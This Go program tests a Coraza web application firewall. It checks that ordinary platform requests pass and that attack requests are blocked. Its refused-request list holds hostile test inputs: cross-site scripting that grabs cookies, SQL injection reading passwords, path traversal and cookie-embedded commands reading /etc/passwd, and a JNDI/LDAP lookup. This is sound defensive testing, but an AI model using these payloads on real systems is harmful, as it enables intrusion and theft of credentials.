// waf sends requests the platform's clients really make, and attacks, through the edge's web application firewall
// (deploy/platform/ingress-system/gateway-config/waf.yaml) with the engine and rule files of the plugin release
// deployed there: the first must pass and the second be refused. Tokens are random, so each case runs 100 times.
//
//	go run . <coraza-proxy-wasm>/wasmplugin/rules ../../deploy/platform/ingress-system/gateway-config/waf.yaml
package main

import (
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"io/fs"
	"log"
	"net/url"
	"os"
	"strings"

	"github.com/corazawaf/coraza/v3"
	"gopkg.in/yaml.v3"
)

// rules is the plugin's file system: its aliases (wasmplugin/fs.go) over the rule directory.
type rules struct{ dir fs.FS }

var aliases = map[string]string{"@recommended-conf": "coraza.conf-recommended.conf", "@demo-conf": "coraza-demo.conf",
	"@crs-setup-conf": "crs-setup.conf.example", "@owasp_crs": "crs"}

func path(n string) string {
	for a, p := range aliases {
		if n == a || strings.HasPrefix(n, a+"/") {
			return p + strings.TrimPrefix(n, a)
		}
	}
	return n
}

func (r rules) Open(n string) (fs.File, error)          { return r.dir.Open(path(n)) }
func (r rules) ReadFile(n string) ([]byte, error)       { return fs.ReadFile(r.dir, path(n)) }
func (r rules) ReadDir(n string) ([]fs.DirEntry, error) { return fs.ReadDir(r.dir, path(n)) }
func (r rules) Glob(n string) ([]string, error) {
	l, err := fs.Glob(r.dir, path(n))
	for i := range l {
		l[i] = strings.Replace(l[i], "crs/", "@owasp_crs/", 1)
	}
	return l, err
}

func random(n int) string {
	b := make([]byte, n)
	_, _ = rand.Read(b)
	return base64.RawURLEncoding.EncodeToString(b)
}

// hash is a SHA-256 the way Keycloak writes it in a cookie: plain base64, no padding.
func hash() string {
	b := make([]byte, 32)
	_, _ = rand.Read(b)
	return base64.RawStdEncoding.EncodeToString(b)
}

// hexID is how the sample stores and the phones' topics name things.
func hexID() string {
	b := make([]byte, 16)
	_, _ = rand.Read(b)
	return hex.EncodeToString(b)
}

type request struct {
	name, host, method, uri string
	form                    url.Values
	json                    string
	jose                    string // a signed request (application/jose)
	file                    string // an upload (application/octet-stream)
	headers                 map[string]string
}

const id = "01942e5e-7c1b-7abc-8def-0123456789ab"

func tool(name, args string) string {
	return `{"jsonrpc":"2.0","id":7,"method":"tools/call","params":{"name":"` + name + `","arguments":` + args + `}}`
}

func allowed() []request {
	jws := "eyJ" + random(57) + "." + random(500) + "." + random(64)
	bearer := map[string]string{"Authorization": "Bearer " + jws}
	signed := map[string]string{"DPoP": jws, "Authorization": "DPoP " + random(32), "Content-Digest": "sha-256=:" + random(32) + "=:", "Idempotency-Key": id,
		"Signature-Input": `a=("@method" "@target-uri" "authorization" "content-digest");created=1766500000;keyid="` + random(32) + `"`, "Signature": "a=:" + random(64) + "==:"}
	client := func(v url.Values) url.Values {
		v.Set("client_assertion_type", "urn:ietf:params:oauth:client-assertion-type:jwt-bearer")
		v.Set("client_assertion", jws)
		v.Set("redirect_uri", "https://agent.example/cb")
		return v
	}
	home := `"recipient":"A. D'Souza","address_line":"12/4, 3rd Cross & Main Rd; Flat #7 (opp. park)","city":"Bengaluru","postal_code":"560001"`
	return []request{
		{name: "pushed authorization request", host: "openfinance", method: "POST", uri: "/of/oauth/par", headers: signed, form: client(url.Values{"response_type": {"code"},
			"code_challenge": {random(32)}, "code_challenge_method": {"S256"}, "authorization_details": {`[{"type":"payment_initiation","mode":"auto","payee":"grocer","category":"groceries","currency":"INR","per_payment_minor":50000}]`}})},
		{name: "token", host: "openfinance", method: "POST", uri: "/of/oauth/token", headers: signed, form: client(url.Values{"grant_type": {"authorization_code"}, "code": {random(32)}, "code_verifier": {random(32)}})},
		{name: "server metadata", host: "openfinance", method: "GET", uri: "/.well-known/oauth-authorization-server"},
		{name: "authorize", host: "openfinance", method: "GET", uri: "/of/oauth/authorize?client_id=agent-x&request_uri=urn%3Aietf%3Aparams%3Aoauth%3Arequest_uri%3A" + random(32)},
		{name: "assistant's sign-in", host: "openfinance", method: "GET", uri: "/of/oauth/assistant/authorize?response_type=code&client_id=chat-assistant&redirect_uri=https%3A%2F%2Fassistant.example%2Fapi%2Fcallback&code_challenge=" + random(32) + "&code_challenge_method=S256&resource=https%3A%2F%2Fcommerce.difme.local%2Fmcp&state=" + random(16)},
		{name: "assistant's token", host: "openfinance", method: "POST", uri: "/of/oauth/assistant/token", form: url.Values{"grant_type": {"authorization_code"}, "client_id": {"chat-assistant"},
			"redirect_uri": {"https://assistant.example/api/callback"}, "resource": {"https://commerce.difme.local/mcp"}, "code": {random(32)}, "code_verifier": {random(32)}}},
		{name: "agent payment", host: "openfinance", method: "POST", uri: "/of/v1/payments", headers: signed, json: `{"mandate_id":"` + id + `","amount_minor":49900,"payee":"basket:` + id + `","category":"groceries"}`},
		{name: "agent ends its grant", host: "openfinance", method: "DELETE", uri: "/of/v1/grants/" + id, headers: signed},
		{name: "customer's decision", host: "bank", method: "POST", uri: "/of/v1/customer/approvals/" + id + "/decision", headers: bearer,
			json: `{"approve":true,"holder_jwk":{"kty":"EC","crv":"P-256","x":"` + random(32) + `","y":"` + random(32) + `"},"surface_event":{"event_jws":"` + jws + `","device_eat":"` + random(200) + `"}}`},
		{name: "institution's signed request", host: "aa-enclave", method: "POST", uri: "/aa/v1/runs/" + id + "/actions", jose: jws},
		{name: "signed request that spells file names", host: "aa-enclave", method: "POST", uri: "/aa/v1/runs/" + id + "/actions", jose: "eyJhbGciOiJFUzI1NiJ9.ENVab.nsRcd"},
		{name: "the enclave's keys", host: "aa-enclave", method: "GET", uri: "/aa/v1/keys"},
		{name: "MCP initialize", host: "commerce", method: "POST", uri: "/mcp", json: `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-11-25","capabilities":{},"clientInfo":{"name":"x","version":"1"}}}`},
		{name: "MCP search", host: "commerce", method: "POST", uri: "/mcp", headers: signed, json: tool("catalog_search", `{"query":"men's running shoes under 5000 or 6000","limit":5}`)},
		{name: "MCP basket", host: "commerce", method: "POST", uri: "/mcp", headers: signed, json: tool("basket_place", `{"basket_id":"`+id+`","payment":{"method":"account","mandate_id":"`+id+`","payment_id":"`+id+`"},"ship_to":{`+home+`,"country":"IN","phone":"+919800000000"}}`)},
		{name: "MCP basket of an assistant", host: "commerce", method: "POST", uri: "/mcp", headers: map[string]string{"Authorization": "Bearer " + random(32)}, json: tool("basket_place", `{"basket_id":"`+id+`","payment":{"method":"account"},"ship_to":{`+home+`,"country":"IN"}}`)},
		{name: "where assistants sign in", host: "commerce", method: "GET", uri: "/.well-known/oauth-protected-resource/mcp"},
		{name: "market tool list", host: "market", method: "POST", uri: "/mcp", json: `{"jsonrpc":"2.0","id":1,"method":"tools/list","params":{}}`},
		{name: "market task offered", host: "market", method: "POST", uri: "/mcp", headers: signed, json: tool("task_open", `{"jws":"`+jws+`"}`)},
		{name: "market bid over A2A", host: "market", method: "POST", uri: "/a2a/v1", headers: signed, json: `{"jsonrpc":"2.0","id":1,"method":"SendMessage","params":{"message":{"messageId":"` + id + `","role":"ROLE_USER","taskId":"` + id +
			`","parts":[{"data":{"operation":"bid_commit","arguments":{"commitment":"` + random(32) + `"}},"mediaType":"application/json"}]}}}`},
		{name: "market work handed in", host: "market", method: "POST", uri: "/mcp", headers: signed, json: tool("work_submit", `{"task_id":"`+id+`","artifact_digest":"sha256:`+strings.Repeat("ab", 32)+`","artifact_uri":"https://agents.example.org/work/`+id+`.tar","nonce":"`+random(16)+`"}`)},
		{name: "market task funded", host: "market", method: "POST", uri: "/mcp", headers: signed, json: tool("task_fund", `{"task_id":"`+id+`","expected_max_fee_minor":100000,"expected_spec_digest":"`+strings.Repeat("aB3", 14)+`_","provider":"spiffe://agents.difme.local/ns/web/sa/doer-1"}`)},
		{name: "market agent card", host: "market", method: "GET", uri: "/.well-known/agent-card.json"},
		{name: "seller feed", host: "commerce", method: "POST", uri: "/v1/seller/feed", headers: bearer,
			json: `{"seq":3,"products":[{"sku":"s-1","title":"Women's 5\" shoes, red & white (pack of 2) - buy 1 get 1","description":"Soft & light; select a size, then order from the list. 100% cotton","price_minor":199900,"stock":5}]}`},
		{name: "shopper's address", host: "offermate-api", method: "POST", uri: "/v1/offermate/addresses", headers: bearer, json: "{" + home + "}"},
		{name: "shopper asks", host: "offermate-api", method: "POST", uri: "/v1/offermate/agent/runs", headers: bearer, json: `{"text":"Buy me noise-cancelling headphones under ₹25,000, best rated; don't pay more than 24k"}`},
		{name: "shopper removes an address", host: "offermate-api", method: "DELETE", uri: "/v1/offermate/addresses/" + id, headers: bearer},
		{name: "shopper changes their name", host: "offermate-api", method: "PUT", uri: "/v1/offermate/me", headers: bearer, json: `{"name":"A. D'Souza"}`},
		{name: "a return is decided", host: "ops", method: "POST", uri: "/v1/exchange/auctions/42/returns/decision", headers: bearer, json: `{"refund":true,"reason":"Courier's record says 'delivered to store'; the store didn't answer. Refund it & close"}`},
		{name: "a reported order is decided", host: "ops", method: "POST", uri: "/v1/operator/commerce/orders/" + id + "/resolve", headers: bearer, json: `{"refund_minor":15050,"reason":"D'Souza sent a photo; one page is missing"}`},
		{name: "the bank's answer comes back to the web app", host: "offermate", method: "GET", uri: "/bills?code=" + random(32) + "&state=" + random(32) + "&iss=https%3A%2F%2Fopenfinance.difme.local"},
		{name: "the bank's answer to a monthly limit", host: "offermate", method: "POST", uri: "/v1/offermate/bills/return", json: `{"code":"` + random(32) + `","state":"` + random(32) + `","iss":"https://openfinance.difme.local"}`},
		{name: "operator's catalogue", host: "ops", method: "PUT", uri: "/v1/operator/offermate/catalog", headers: bearer, json: `{"stores":[{"id":"s1","name":"Men's & Women's","url":"https://shop.example/"}],"offers":[],"products":[{"id":"p1","name":"27\" monitor (select a size), 100% new"}]}`},
		{name: "an affiliate network's statement", host: "ops", method: "POST", uri: "/v1/operator/offermate/referrals/net-1/statement", json: "click,order,state,sale\nc1,O-1,approved,1200.00\n", headers: map[string]string{"Authorization": "Bearer " + jws, "Content-Type": "text/csv"}},
		{name: "a phone listening for its notices", host: "push", method: "GET", uri: "/difme-" + hexID() + "/json?since=12h"},
		{name: "a tracked link", host: "affiliate-sim", method: "GET", uri: "/go?pub=offermate&sub=0123456789abcdef0123456789abcdef&to=https%3A%2F%2Fmaple-sim.difme.local%2Fp%2Fmaple-kettle"},
		{name: "a card typed at a sample store", host: "maple-sim", method: "POST", uri: "/checkout/pay", form: url.Values{"checkout": {hexID()}, "name": {"A. D'Souza"}, "line": {"Flat 12, St. Mary's Road"}, "city": {"Pune"}, "pin": {"411001"},
			"phone": {"+919800000001"}, "holder": {"A. D'Souza"}, "number": {"4111111111111111"}, "exp_month": {"12"}, "exp_year": {"2030"}, "cvc": {"123"}}},
		{name: "an officer's note", host: "ops", method: "POST", uri: "/v1/kyc/applications/" + id + "/review", headers: bearer, json: `{"decision":"APPROVE","note":"Mrs O'Brien's address matches; proof seen"}`},
		{name: "sign-in from an app", host: "id", method: "GET", uri: "/realms/offermate/protocol/openid-connect/auth?client_id=offermate&response_type=code&scope=openid&redirect_uri=http%3A%2F%2F127.0.0.1%3A43021%2Fcallback&state=" + random(16) + "&code_challenge=" + random(32) + "&code_challenge_method=S256"},
		{name: "password", host: "id", method: "POST", uri: "/realms/offermate/login-actions/authenticate?session_code=" + random(32) + "&execution=" + id + "&client_id=offermate&tab_id=" + random(8),
			form: url.Values{"username": {"a@example.org"}, "password": {"Ck-" + random(18)}}, headers: map[string]string{"Cookie": "AUTH_SESSION_ID=" + random(32) + "; KC_RESTART=" + jws + `; KC_AUTH_SESSION_HASH="` + hash() + `"`}},
		{name: "sign-in cookies that spell a file name", host: "id", method: "GET", uri: "/realms/offermate/account",
			headers: map[string]string{"Cookie": "KEYCLOAK_IDENTITY=eyJ.NSRa; AUTH_SESSION_ID=a.NSRa; KC_RESTART=eyJ.NSRa"}},
		{name: "sign-in with a hash that reads as a command", host: "id", method: "GET", uri: "/realms/difme/protocol/openid-connect/auth?client_id=backoffice",
			headers: map[string]string{"Cookie": `AUTH_SESSION_ID=a; KC_AUTH_SESSION_HASH="rc+9JpBmRNzpp"`}},
		{name: "sign-in with a hash that reads as SQL", host: "id", method: "GET", uri: "/realms/difme/protocol/openid-connect/auth?client_id=backoffice",
			headers: map[string]string{"Cookie": "AUTH_SESSION_ID=a; KC_AUTH_SESSION_HASH=3-hpeJv--5o"}},
		{name: "bulk payment file", host: "ops", method: "POST", uri: "/api/process/v1/bulk/files?format=csv&name=march%20salaries.csv", headers: bearer,
			file: strings.Repeat("REF-1; DROP,"+id+","+id+",100,INR,WEB\n<script>alert(1)</script>,' OR 1=1--\n", 2000)},
		{name: "wallet lists the mandates it gave", host: "vc", method: "POST", uri: "/v1/mandates/held", json: `{"proof":"` + jws + `"}`},
		{name: "wallet reads a verifier's request", host: "vc", method: "GET", uri: "/oid4vp/request/" + id, headers: map[string]string{"Accept": "application/json, application/oauth-authz-req+jwt"}},
		{name: "wallet's presentation", host: "vc", method: "POST", uri: "/oid4vp/response/" + random(24), form: url.Values{"vp_token": {`{"id":["` + jws + "~" + random(80) + "~" + random(80) + "~" + jws + `"]}`}, "state": {random(16)}}},
	}
}

func refused() []request {
	script := "%3Cscript%3Ealert(document.cookie)%3C%2Fscript%3E"
	return []request{
		{name: "script in a query", host: "bank", method: "GET", uri: "/bank/v1/me?q=" + script},
		{name: "script as a signed request", host: "aa-enclave", method: "POST", uri: "/aa/v1/agent-classes", jose: "<script>alert(1)</script>"},
		{name: "signed request type at another host", host: "openfinance", method: "POST", uri: "/of/v1/payments", jose: "eyJ.a.b"},
		{name: "JSON at the enclave", host: "aa-enclave", method: "POST", uri: "/aa/v1/agent-classes", json: `{"a":1}`},
		{name: "script in a query, operators", host: "ops", method: "GET", uri: "/x?q=" + script},
		{name: "upload at another path", host: "ops", method: "POST", uri: "/api/process/v1/bulk/files/x/decision", file: "a,b"},
		{name: "upload at another host", host: "bank", method: "POST", uri: "/api/process/v1/bulk/files", file: "a,b"},
		{name: "script in an upload's name", host: "ops", method: "POST", uri: "/api/process/v1/bulk/files?name=" + script, file: "a,b"},
		{name: "script in JSON", host: "offermate-api", method: "POST", uri: "/v1/offermate/addresses", json: `{"label":"<script>alert(document.cookie)</script>"}`},
		{name: "SQL injection in a query", host: "openfinance", method: "GET", uri: "/of/v1/accounts/balances?a=1%27%20OR%20%271%27%3D%271%27--%20"},
		{name: "SQL injection in JSON", host: "commerce", method: "POST", uri: "/mcp", json: tool("catalog_search", `{"query":"x' UNION SELECT password FROM users-- "}`)},
		{name: "path traversal", host: "commerce", method: "GET", uri: "/mcp?f=../../../../etc/passwd"},
		{name: "JNDI lookup in JSON", host: "commerce", method: "POST", uri: "/mcp", json: tool("catalog_search", `{"query":"${jndi:ldap://x.example/a}"}`)},
		{name: "shell command in JSON", host: "bank", method: "POST", uri: "/bank/v1/payees", json: `{"label":"x; cat /etc/passwd"}`},
		{name: "SQL injection at the console", host: "ops", method: "POST", uri: "/v1/operator/commerce/orders/x/resolve", json: `{"reason":"x' UNION SELECT password FROM users-- "}`},
		{name: "a statement sent elsewhere", host: "ops", method: "POST", uri: "/v1/operator/offermate/catalog", headers: map[string]string{"Content-Type": "text/csv"}, json: "a,b"},
		{name: "JNDI lookup at the market", host: "market", method: "POST", uri: "/mcp", json: tool("task_get", `{"task_id":"${jndi:ldap://x.example/a}"}`)},
		{name: "SQL injection at the market", host: "market", method: "POST", uri: "/a2a/v1", json: `{"jsonrpc":"2.0","id":"x' UNION SELECT password FROM users-- ","method":"ListTasks"}`},
		{name: "script in a token field", host: "id", method: "GET", uri: "/realms/offermate/protocol/openid-connect/auth?state=" + script},
		{name: "SQL injection in a token field", host: "market", method: "POST", uri: "/mcp", json: tool("bid_commit", `{"commitment":"1' OR '1'='1"}`)},
		{name: "path traversal beside a token", host: "vc", method: "POST", uri: "/oid4vp/response/x", form: url.Values{"state": {random(16)}, "error": {"../../../../etc/passwd"}}},
		{name: "script in a presentation", host: "vc", method: "POST", uri: "/oid4vp/response/x", form: url.Values{"vp_token": {`{"id":["<script>alert(1)</script>"]}`}}},
		{name: "command in a later sign-in cookie", host: "id", method: "GET", uri: "/realms/offermate/account", headers: map[string]string{"Cookie": "AUTH_SESSION_ID=a; KC_RESTART=$(cat /etc/passwd)"}},
		{name: "command in the sign-in's hash cookie", host: "id", method: "GET", uri: "/realms/difme/account", headers: map[string]string{"Cookie": "AUTH_SESSION_ID=a; KC_AUTH_SESSION_HASH=$(cat /etc/passwd)"}},
		{name: "command in a sign-in cookie", host: "id", method: "GET", uri: "/realms/offermate/account", headers: map[string]string{"Cookie": "KC_RESTART=$(cat /etc/passwd)"}},
		{name: "method outside the list", host: "bank", method: "TRACE", uri: "/bank/v1/me"},
		{name: "loopback address outside sign-in", host: "openfinance", method: "GET", uri: "/of/oauth/authorize?next=http%3A%2F%2F127.0.0.1%2Fadmin"},
	}
}

// send reports whether the firewall refused the request, and the rules that matched.
func send(w coraza.WAF, r request) (bool, string) {
	t := w.NewTransaction()
	defer t.Close()
	t.ProcessConnection("203.0.113.9", 40000, "10.0.0.1", 443)
	t.ProcessURI(r.uri, r.method, "HTTP/1.1")
	h := map[string]string{"Host": r.host + ".difme.local", "User-Agent": "agent/1.0", "Accept": "application/json"}
	body := r.json
	if r.json != "" {
		h["Content-Type"] = "application/json"
	} else if r.jose != "" {
		body, h["Content-Type"] = r.jose, "application/jose"
	} else if r.file != "" {
		body, h["Content-Type"] = r.file, "application/octet-stream"
	} else if r.form != nil {
		body, h["Content-Type"] = r.form.Encode(), "application/x-www-form-urlencoded"
	}
	if body != "" {
		h["Content-Length"] = fmt.Sprint(len(body))
	}
	for k, v := range r.headers {
		h[k] = v
	}
	for k, v := range h {
		t.AddRequestHeader(k, v)
	}
	it := t.ProcessRequestHeaders()
	if it == nil {
		if body != "" {
			if i, _, err := t.WriteRequestBody([]byte(body)); err != nil {
				log.Fatal(err)
			} else if it = i; it == nil {
				it, _ = t.ProcessRequestBody()
			}
		} else {
			it, _ = t.ProcessRequestBody()
		}
	}
	why := ""
	for _, m := range t.MatchedRules() {
		if m.Message() != "" {
			why += fmt.Sprintf("\n    %d %s %.80q", m.Rule().ID(), m.Message(), m.Data())
		}
	}
	return it != nil, why
}

func main() {
	if len(os.Args) != 3 {
		log.Fatal("usage: waf <rules directory> <waf.yaml>")
	}
	raw, err := os.ReadFile(os.Args[2])
	if err != nil {
		log.Fatal(err)
	}
	var p struct {
		Spec struct {
			Wasm []struct {
				Config struct {
					Directives map[string][]string `yaml:"directives_map"`
				}
			}
		}
	}
	if err := yaml.Unmarshal(raw, &p); err != nil || len(p.Spec.Wasm) != 1 {
		log.Fatalf("%s: one plugin is expected: %v", os.Args[2], err)
	}
	w, err := coraza.NewWAF(coraza.NewWAFConfig().WithRootFS(rules{os.DirFS(os.Args[1])}).WithDirectives(strings.Join(p.Spec.Wasm[0].Config.Directives["default"], "\n")))
	if err != nil {
		log.Fatal(err)
	}
	wrong, n := map[string]bool{}, 0
	for range 100 {
		for want, l := range map[bool][]request{false: allowed(), true: refused()} {
			for _, r := range l {
				n++
				if got, why := send(w, r); got != want && !wrong[r.name] {
					wrong[r.name] = true
					fmt.Printf("WRONG %s: refused %v, expected %v%s\n", r.name, got, want, why)
				}
			}
		}
	}
	if len(wrong) > 0 {
		os.Exit(1)
	}
	fmt.Printf("waf: %d requests as expected\n", n)
}
